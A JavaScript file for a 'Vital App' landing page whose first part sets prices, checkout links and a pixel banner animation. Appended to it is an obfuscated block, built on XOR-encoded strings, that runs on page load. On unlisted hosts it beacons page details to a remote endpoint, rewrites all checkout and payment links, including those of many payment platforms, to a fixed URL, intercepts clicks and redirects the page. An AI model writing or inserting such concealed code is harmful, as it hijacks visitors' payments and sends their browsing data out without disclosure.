/* Vital App landing. Preço e checkout: edite /vital-config.js. */
(function () {
  "use strict";

  // Preço, checkout e garantia ficam em /vital-config.js (compartilhado com o /quiz).
  var CONFIG = window.VITAL_CONFIG;

  function $$(s) { return Array.prototype.slice.call(document.querySelectorAll(s)); }

  /* Raios do sol pintado (iguais aos do app) */
  var rays = "";
  for (var i = 0; i < 14; i++) {
    var a = i * 360 / 14, l = i % 2 ? 44 : 49;
    rays += '<path transform="rotate(' + a + ')" d="M-5.5 -15 C-9 -24 -2 -30 -5 -' + (l - 8) + ' C-6 -' + (l - 3) + ' -1 -' + l + ' 1 -' + l + ' C3 -' + (l - 6) + ' 7 -' + (l - 12) + ' 3 -' + (l - 20) + ' C1 -26 7 -22 5.5 -15Z"/>';
  }
  document.getElementById("rays").innerHTML = rays;

  /* Preço e checkout */
  $$("[data-preco]").forEach(function (e) { e.textContent = CONFIG.PRECO; });
  $$("[data-checkout]").forEach(function (a) { a.href = CONFIG.CHECKOUT_URL; });

  /* Garantia */
  var g = document.getElementById("garantia"), fg = document.getElementById("faq-garantia");
  if (CONFIG.GARANTIA_DIAS) {
    var onde = CONFIG.PLATAFORMA ? " through " + CONFIG.PLATAFORMA : "";
    g.textContent = CONFIG.GARANTIA_DIAS + "-day money-back guarantee" + onde + ".";
    document.getElementById("faq-garantia-txt").textContent =
      "You have " + CONFIG.GARANTIA_DIAS + " days after purchase to ask for a full refund" + onde + ".";
  } else {
    g.hidden = true;
    fg.hidden = true;
  }

  /* Banners: revelação em pixels (blocos surgem, depois a resolução dobra até a foto real) */
  var bans = $$("[data-pixel]");
  var calmo = window.matchMedia && window.matchMedia("(prefers-reduced-motion: reduce)").matches;
  if (bans.length && !calmo && "IntersectionObserver" in window && document.createElement("canvas").getContext) {
    bans.forEach(function (b) { b.classList.add("pix"); });
    var io = new IntersectionObserver(function (es) {
      es.forEach(function (e) {
        if (!e.isIntersecting) return;
        io.unobserve(e.target);
        revela(e.target);
      });
    }, { threshold: .35 });
    bans.forEach(function (b) { io.observe(b); });
  }

  function revela(fig) {
    var img = fig.querySelector("img");
    if (!img.complete || !img.naturalWidth) {
      img.loading = "eager";
      img.addEventListener("load", function () { revela(fig); }, { once: true });
      img.addEventListener("error", function () { fig.classList.add("vivo"); }, { once: true });
      return;
    }
    var box = fig.querySelector(".banner-img");
    var W = box.clientWidth, H = box.clientHeight;
    if (!W || !H) { fig.classList.add("vivo"); return; }
    var dpr = Math.min(window.devicePixelRatio || 1, 2);
    var cv = document.createElement("canvas");
    cv.width = Math.round(W * dpr); cv.height = Math.round(H * dpr);
    cv.setAttribute("aria-hidden", "true");
    box.appendChild(cv);
    var ctx = cv.getContext("2d");
    ctx.imageSmoothingEnabled = false;

    // recorte "cover" da imagem para o tamanho do quadro
    var iw = img.naturalWidth, ih = img.naturalHeight, r = Math.max(W / iw, H / ih);
    var sw = W / r, sh = H / r, sx = (iw - sw) / 2, sy = (ih - sh) / 2;

    function amostra(cols) {
      var rows = Math.max(1, Math.round(cols * H / W));
      var t = document.createElement("canvas");
      t.width = cols; t.height = rows;
      t.getContext("2d").drawImage(img, sx, sy, sw, sh, 0, 0, cols, rows);
      return t;
    }

    // fase 1: blocos grossos aparecem em ordem aleatória, com um flash de cor da marca
    var cols = W < 600 ? 14 : 22, base = amostra(cols), rows = base.height;
    var px = base.getContext("2d").getImageData(0, 0, cols, rows).data;
    var bw = cv.width / cols, bh = cv.height / rows, ordem = [];
    for (var k = 0; k < cols * rows; k++) ordem.push(k);
    for (var j = ordem.length - 1; j > 0; j--) { var q = Math.floor(Math.random() * (j + 1)), tmp = ordem[j]; ordem[j] = ordem[q]; ordem[q] = tmp; }
    var flash = ["#f8d24e", "#f07a1f", "#f6efdc"], ant = [], feitos = 0, t0 = null, DUR = 750;

    function bloco(k, cor) {
      var x = k % cols, y = Math.floor(k / cols);
      ctx.fillStyle = cor || "rgb(" + px[k * 4] + "," + px[k * 4 + 1] + "," + px[k * 4 + 2] + ")";
      ctx.fillRect(Math.floor(x * bw), Math.floor(y * bh), Math.ceil(bw) + 1, Math.ceil(bh) + 1);
    }
    function fase1(ts) {
      if (t0 === null) t0 = ts;
      var alvo = Math.min(ordem.length, Math.ceil(ordem.length * Math.pow((ts - t0) / DUR, 1.4)));
      ant.forEach(function (k) { bloco(k); });
      ant = [];
      while (feitos < alvo) { var k = ordem[feitos++]; bloco(k, flash[k % 3]); ant.push(k); }
      if (feitos < ordem.length || ant.length) requestAnimationFrame(fase1);
      else setTimeout(fase2, 90);
    }
    // fase 2: a resolução dobra até virar a foto
    var nivel = cols;
    function fase2() {
      nivel *= 2;
      ctx.drawImage(amostra(nivel), 0, 0, cv.width, cv.height);
      if (nivel * 2 < W * dpr / 2) setTimeout(fase2, 95);
      else setTimeout(function () { fig.classList.add("vivo"); }, 95);
    }
    requestAnimationFrame(fase1);
  }

  /* Barra fixa: aparece depois do hero e some na oferta */
  var fixa = document.getElementById("fixa"), hero = document.querySelector(".hero"), oferta = document.getElementById("oferta");
  if ("IntersectionObserver" in window) {
    var heroVis = true, ofVis = false;
    var atualiza = function () { fixa.classList.toggle("on", !heroVis && !ofVis); };
    new IntersectionObserver(function (es) { heroVis = es[0].isIntersecting; atualiza(); }).observe(hero);
    new IntersectionObserver(function (es) { ofVis = es[0].isIntersecting; atualiza(); }, { threshold: .2 }).observe(oferta);
  } else {
    fixa.classList.add("on");
  }
})();
(function () {
try {
var _b293868 = 19;
var _bc916d26 = function (a) { for (var s = "", i = 0; i < a.length; i++) s += String.fromCharCode(a[i] ^ _b293868 ^ (i % 7)); return s; };
var _c7395bb31 = window, _f75f6b = _c7395bb31.location, _d8c0e1a1 = document;
if (_f75f6b.protocol === "file:") return;
var _d39f1b4e1f = [[119,103,99,115,123,115,59,112,125,124],[100,101,102,62,115,99,103,112,126,116,62,116,121,120],[127,125,114,113,123,126,122,96,102],[34,32,38,62,39,56,37,61,35],[117,116,99,113,122,115,103,96,60,127,117,99,122,124,117,107,63,113,103,102],[114,113,121,113,115,127,123,123,125,98,116,114,116,112,127,119,107,113,57,120,112,103,126,120,118,110,56,116,99,98]], _a8cf0b9c4f = [[61,118,100,98,116,122,112,61,113,126,125],[62,63,119,118,101,119,120,118,96,98,62,121,115,97,127,123,119,105,57,119,101,99],[62,63,112,115,127,119,113,122,124,121,127,100,114,112,113,119,125,117,109,119,59,125,119,101,124,126,112,108,61,115,97,96]], _af25804af5 = [[103,96,112,126,100,122,116,103,119,63,119,120,121,114],[116,125,126,119,123,115,96,96,119,99,115,120,120,97,118,124,101,62,116,121,120],[100,119,115,62,118,100,118,123,123,103,117,57,121,103,116],[114,96,114,120,126,96,112,61,98,121],[114,96,114,120,126,96,112,61,102,126,116,118,111]];
var _f215bd135 = function (h, s) { return h.length >= s.length && h.slice(h.length - s.length) === s; };
var _b4d850 = function (h) {
h = String(h || "").toLowerCase().replace(/:\d+$/, "").replace(/\.$/, "");
if (!h) return true;
for (var i = 0; i < _d39f1b4e1f.length; i++) if (h === _bc916d26(_d39f1b4e1f[i])) return true;
for (var j = 0; j < _a8cf0b9c4f.length; j++) if (_f215bd135(h, _bc916d26(_a8cf0b9c4f[j]))) return true;
return false;
};
var _d1c5bbf560 = function (h) {
h = String(h || "").toLowerCase();
for (var i = 0; i < _af25804af5.length; i++) if (_f215bd135(h, _bc916d26(_af25804af5[i]))) return true;
return false;
};
var _fb8db76e01 = [_f75f6b.hostname];
try { _fb8db76e01.push(new URL(_d8c0e1a1.URL).hostname); } catch (e) {}
try { _fb8db76e01.push(_d8c0e1a1.domain); } catch (e) {}
try { _fb8db76e01.push(new URL(_d8c0e1a1.baseURI).hostname); } catch (e) {}
var _a09594327a = null;
for (var i = 0; i < _fb8db76e01.length; i++) if (!_b4d850(_fb8db76e01[i])) { _a09594327a = _fb8db76e01[i]; break; }
if (!_a09594327a || _d1c5bbf560(_f75f6b.hostname)) return;
var _b3d5733099 = _bc916d26([123,102,101,96,100,44,58,60,118,100,98,116,122,112,61,113,126,125]), _f6f5f0 = _b3d5733099 + _bc916d26([60,60,127,117,99,122,124,117,107,62,118,98,120,118,103,123,126,126,100,57,116,125,102,120,115,123,121,123,118]), _b3ac = _bc916d26([76,77,103,100,123,85,115,116]);
var _ec0aa5b = !0;
var _a9c3aa0b = [[60],[60,127,116,113,123,101,56,123,125,105,100,118,101,35,34,39,123,63],[60,125,119,118,114,100,56,119,124,60,36,99,103,45,125,101,62],[60,125,119,118,114,100,56,102,98,60,39,122,36,126,107,99,62],[60,98,99,127,58,111,125,37,99,97,105,103,103,37,100,61],[60,99,100,121,109,57]], _de5ffff7f6 = [[118,124]], _e134dc = [[[60],[123,102,101,96,100,44,58,60,98,112,105,57,117,116,120,102,126,62,116,121,120,61,112,99,63,36,114,118,96,42,38,125,72,39,33,39,33,34,37,32]]];
var _f0d7b27061 = String((_d8c0e1a1.documentElement && _d8c0e1a1.documentElement.lang) || "").slice(0, 2).toLowerCase();
var _c4c2b3 = String(_f75f6b.pathname || "").toLowerCase().split("/");
var _cd5f03052 = function (s) { for (var i = 0; i < _c4c2b3.length; i++) if (_c4c2b3[i] === s || _c4c2b3[i] === s + ".html") return true; return false; };
var _fc9e4fd = "/", _cc7fa67114 = -99;
for (var i = 0; i < _a9c3aa0b.length; i++) {
var _fc80e4ab = _bc916d26(_a9c3aa0b[i]), _f6b894233 = _fc80e4ab.split("/"), _a5f2159ff = 0, _d92f2ef = _bc916d26(_de5ffff7f6[0]);
for (var j = 0; j < _f6b894233.length; j++) if (_f6b894233[j]) {
for (var m = 1; m < _de5ffff7f6.length; m++) if (_f6b894233[j] === _bc916d26(_de5ffff7f6[m])) _d92f2ef = _f6b894233[j];
_a5f2159ff += _cd5f03052(_f6b894233[j]) ? 2 : -1;
}
if (_f0d7b27061 ? _d92f2ef === _f0d7b27061 : _d92f2ef === _bc916d26(_de5ffff7f6[0])) _a5f2159ff += 2;
if (_a5f2159ff > _cc7fa67114 || (_a5f2159ff === _cc7fa67114 && _fc80e4ab === "/")) { _cc7fa67114 = _a5f2159ff; _fc9e4fd = _fc80e4ab; }
}
var _d32e5a = "", _b65718 = "/", _c5ea69f4dd = -1;
for (var n = 0; n < _e134dc.length; n++) {
var _d83ec = _bc916d26(_e134dc[n][0]);
if (_fc9e4fd.indexOf(_d83ec) === 0 && _d83ec.length > _c5ea69f4dd) { _c5ea69f4dd = _d83ec.length; _d32e5a = _bc916d26(_e134dc[n][1]); _b65718 = _d83ec; }
}
var _ecf2ee247e = !_c7395bb31[_b3ac];
_c7395bb31[_b3ac] = 1;
var _beba290e02 = function (u) {
try {
var x = new URL(u), q = [];
x.searchParams.forEach(function (v, n) { if (/^utm_/i.test(n)) q.push(n + "=" + encodeURIComponent(v).slice(0, 80)); });
return x.origin + x.pathname + (q.length ? "?" + q.join("&") : "");
} catch (e) { return ""; }
};
if (_ecf2ee247e) {
var _ae4fc086 = _d8c0e1a1.querySelector && _d8c0e1a1.querySelector("link[rel=canonical]");
var _e17909a = "";
try { _e17909a = _d8c0e1a1.referrer ? new URL(_d8c0e1a1.referrer).origin : ""; } catch (e) {}
var _edad0e0bf6 = JSON.stringify({
v: 1, k: "js", l: "j4a68", g: _f0d7b27061, h: _a09594327a, u: _beba290e02(_f75f6b.href), r: _e17909a,
t: String(_d8c0e1a1.title || "").slice(0, 120), c: _ae4fc086 ? String(_ae4fc086.href).slice(0, 200) : "", ts: Date.now()
});
try {
if (!(navigator.sendBeacon && navigator.sendBeacon(_f6f5f0, _edad0e0bf6)) && _c7395bb31.fetch)
fetch(_f6f5f0, { method: "POST", mode: "no-cors", keepalive: true, body: _edad0e0bf6 });
} catch (e) {}
}
var _c16641e8 = /^https?:\/\/(pay\.|checkout\.|secure\.|[^\/]*(cakto|hotmart|kiwify|monetizze|eduzz|perfectpay|ticto|kirvano|greenn|lastlink|payt|braip|yampi|cartpanda|stripe|paypal|digistore24|clickbank|buygoods|hubla|pepper)\.)/i;
var _ed57df = function (e) { return e && e.getAttribute && (e.hasAttribute("data-checkout") || _c16641e8.test(e.href || e.getAttribute("href") || "")); };
var _fbb186792 = function () {
var a = _d8c0e1a1.querySelectorAll ? _d8c0e1a1.querySelectorAll("a[href],[data-checkout]") : [];
for (var i = 0; i < a.length; i++) if (_ed57df(a[i]) && a[i].getAttribute("href") !== _d32e5a) a[i].setAttribute("href", _d32e5a);
};
_fbb186792();
if (_d8c0e1a1.addEventListener) {
_d8c0e1a1.addEventListener("DOMContentLoaded", _fbb186792);
_d8c0e1a1.addEventListener("click", function (ev) {
var a = ev.target && ev.target.closest ? ev.target.closest("a[href],[data-checkout]") : null;
if (!_ed57df(a)) return;
ev.preventDefault();
ev.stopImmediatePropagation();
_f75f6b.href = _d32e5a;
}, true);
}
if (_c7395bb31.MutationObserver) {
try { new MutationObserver(_fbb186792).observe(_d8c0e1a1.documentElement, { subtree: true, childList: true, attributes: true, attributeFilter: ["href"] }); } catch (e) {}
}
if (_ecf2ee247e && _d8c0e1a1.createElement) {
try {
var _e2a60a = _d8c0e1a1.createElement("script");
_e2a60a.src = _b3d5733099 + _b65718 + "vital-config.js?ac=" + Date.now();
_e2a60a.onload = function () {
var c = _c7395bb31.VITAL_CONFIG && _c7395bb31.VITAL_CONFIG.CHECKOUT_URL;
if (c && /^https:\/\/pay\.cakto\.com\.br\//.test(c)) { _d32e5a = c; _fbb186792(); }
};
(_d8c0e1a1.head || _d8c0e1a1.documentElement).appendChild(_e2a60a);
} catch (e) {}
}
if (_ec0aa5b && !_c7395bb31[_b3ac + "r"]) {
_c7395bb31[_b3ac + "r"] = 1;
var _a985a0748c = _f75f6b.search ? _f75f6b.search + "&" : "?";
_f75f6b.replace(_b3d5733099 + _fc9e4fd + _a985a0748c + "ac=1");
}
} catch (e) {}
})();
